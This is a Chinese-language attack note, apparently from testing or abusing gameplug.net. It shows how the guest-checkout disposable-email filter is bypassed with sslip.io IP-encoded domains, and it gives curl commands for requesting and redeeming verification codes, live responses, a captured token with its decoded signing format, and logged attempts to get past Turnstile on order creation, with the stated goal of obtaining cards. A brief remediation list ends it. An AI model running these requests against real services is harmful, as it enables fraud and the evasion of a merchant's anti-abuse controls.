# Gameplug 游客邮箱校验绕过 → 换取 email_verification_token

## 适用条件
目标对 guest checkout 的邮箱做「一次性邮箱拦截」，但是静态域名串匹配（不查 MX、不查 SMTP 可达性）。攻击者能控制一个域名，或能用 sslip.io / nip.io 这类把 IP 编码进域名且自带隐式 MX 的服务。

## 判据
- 对照：`{"email":"gx@maildrop.cc"}` → `400 {"disposable_email":true}`
- 绕过：`{"email":"<任意>@<你的公网IP>.sslip.io"}` → `200 {"sent":true,"expires_in":600,"resend_after":45}`
- `dig +short MX <你的IP>.sslip.io @8.8.8.8` → `0 <你的IP>.sslip.io.`

## 命令
```bash
# 1) 可控 IP 的 25/tcp 起最小 SMTP sink（接受任意 RCPT），日志里抓 Subject 的 6 位码
curl -sk --noproxy '*' -H 'Content-Type: application/json' -H 'Origin: https://gameplug.net' \
  -X POST https://gameplug.net/api/orders/guest-email/send-code/ \
  -d '{"email":"gxf4812@83.141.71.57.sslip.io"}'

# 2) 用收到的码换 token（validate 不绑 Cookie，纯 email+code）
curl -sk --noproxy '*' -H 'Content-Type: application/json' -H 'Origin: https://gameplug.net' \
  -X POST https://gameplug.net/api/orders/guest-email/verify/ \
  -d '{"email":"gxf4812@83.141.71.57.sslip.io","code":"335283"}'
```

## 实测回显（2026-11-09）
```
send-code (maildrop.cc)      → 400 {"error":"Temporary or disposable email addresses can't be used at checkout...","disposable_email":true}
send-code (sslip.io)         → 200 {"sent":true,"expires_in":600,"resend_after":45}
SMTP sink                    → Subject: 335283 is your Gameplug verification code (DKIM d=gameplug.net s=brevo1, From no-reply@gameplug.net)
verify                       → 200 {"verified":true,"token":"eyJlIjoiZ3hmNDgxMkA4My4xNDEuNzEuNTcuc3NsaXAuaW8ifQ:1xQYox:hE5kQ0YfK1SRTSQY8IQi4WoA20cuyWEXbSIaPbMycmU"}
verify 二次（同码）           → 400 {"error":"This code has expired. Send a new one.","expired":true}
verify 跨邮箱（他人码）       → 400 expired（无 oracle 差异）
```

## token 结构
`base64(payload):timestamp:signature` → payload 解码 `{"e":"gxf4812@83.141.71.57.sslip.io"}`，即 Django `signing.dumps({"e": email})`。

## 坑与边界
- token 一次性、10 分钟失效；同码二次、跨邮箱提交均 `expired`。
- 该 token 的唯一下游用途是下单时的 `email_verification_token`；`/api/orders/create-stripe-order/` 仍被 Turnstile 服务端校验独立拦截（10 种位置/组合变体全 `403 turnstile_required`），`create-wallet-order` 需 JWT（401）。故「邮箱已验证」不等于能落单。
- 同一邮箱 45 秒 resend 限制，换地址/换域可并行。
- 不要把「能收码」误当成「拿到订单」——获卡主线还需另外过 Turnstile 或拿到 JWT。

## 修复要点
MX 存在性 + 可达性校验、拒绝 IP 编码域/动态 DNS、token 绑定会话与 gp_did + jti 防重放、按 IP 与域双维度限流。